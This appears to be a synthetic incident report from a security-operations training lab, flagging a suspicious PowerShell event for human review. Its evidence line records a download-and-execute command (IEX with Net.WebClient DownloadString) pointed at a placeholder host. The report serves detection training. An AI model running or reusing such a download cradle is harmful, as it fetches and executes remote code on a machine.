# Incident 8: Suspicious PowerShell command

- Source: synthetic sample data
- Severity: high
- Host: SOCLAB-WIN
- MITRE ATT&CK: T1059.001
- Status: needs human review

## Summary

No AI summary. Review the evidence below.

## Suggested actions

review logs

## Warnings

- None

## Evidence

    evt-029 2026-01-05T15:00:00+00:00 event=1 {'image': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'commandLine': "powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')", 'user': 'LAB\\student'}
